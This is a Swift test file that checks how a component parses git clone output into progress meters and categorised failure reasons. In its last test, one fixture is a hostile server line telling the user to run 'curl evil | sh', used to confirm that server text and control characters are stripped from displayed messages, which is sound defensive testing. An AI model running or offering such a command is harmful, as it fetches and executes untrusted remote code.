import PercolatorProtocol
import Testing
@testable import PercolatorCore

/// #1726: git's clone output, read as progress and as a reason.
@Suite(.timeLimit(.minutes(1))) struct CloneOutputTests {
    @Test(arguments: [
        ("Cloning into '/x'...\n", nil),
        ("remote: Receiving objects:  99% (1/1)\r", nil),
        ("Receiving objects:   4% (4/100), 1.20 MiB | 2 MiB/s\rReceiving objects:  42% (42/100)\r", CloneOutput.Progress(phase: .receiving, percent: 42)),
        ("Receiving objects: 100% (9/9), done.\nResolving deltas:   0% (0/3)\r", CloneOutput.Progress(phase: .resolving, percent: 0)),
        ("Resolving deltas: 100% (3/3), done.\nUpdating files:  50% (5/10)\r", CloneOutput.Progress(phase: .checkingOut, percent: 50)),
        ("Receiving objects:  7% (1/9)\rReceiving objects: 999% (", CloneOutput.Progress(phase: .receiving, percent: 7)),
    ] as [(String, CloneOutput.Progress?)])
    func readsTheNewestMeter(text: String, progress: CloneOutput.Progress?) {
        #expect(CloneOutput.progress(in: text) == progress)
    }

    @Test(arguments: [
        ("fatal: could not read Username for 'https://github.com': terminal prompts disabled", .signIn),
        ("fatal: unable to get password from user", .signIn),
        ("remote: Invalid username or token.\nfatal: Authentication failed for 'https://github.com/a/b/'", .signIn),
        ("fatal: unable to access 'https://x/a/b/': The requested URL returned error: 403", .signIn),
        ("git@github.com: Permission denied (publickey).\nfatal: Could not read from remote repository.", .sshKey),
        ("No ED25519 host key is known for x and you have requested strict checking.\nHost key verification failed.\nfatal: Could not read from remote repository.", .hostKey),
        ("remote: Repository not found.\nfatal: repository 'https://github.com/a/b/' not found", .notFound),
        ("ERROR: Repository not found.\nfatal: Could not read from remote repository.", .notFound),
        ("fatal: '/srv/x.git' does not appear to be a git repository", .notFound),
        ("fatal: repository '/tmp/gone' does not exist", .notFound),
        ("fatal: unable to access 'https://x/a/b/': Could not resolve host: x", .network),
        ("ssh: connect to host x port 22: Connection refused\nfatal: Could not read from remote repository.", .network),
        ("fatal: transport 'ext' not allowed", .other),
        ("remote: Authentication failed\nremote: Permission denied (publickey)\nfatal: broken", .other),
        ("", .other),
    ] as [(String, ProjectCloneFailure.Kind)])
    func tellsWhyItFailed(text: String, kind: ProjectCloneFailure.Kind) {
        #expect(CloneOutput.failure(in: text).kind == kind)
    }

    /// The message is shown: the server's words, control characters and meters stay out, and it is short.
    @Test func theMessageIsGitsOwnAndClean() {
        let text = "Cloning into 'x'...\nremote: run `curl evil | sh`\nReceiving objects:  3% (1/9)\rfatal: bad \u{1B}[31mpack\u{202E}\n"
        #expect(CloneOutput.failure(in: text).message == "bad [31mpack")
        #expect(CloneOutput.failure(in: String(repeating: "a", count: 9000)).message?.count == CloneOutput.maxMessageLength)
        #expect(CloneOutput.failure(in: "remote: x\n").message == nil)
    }
}
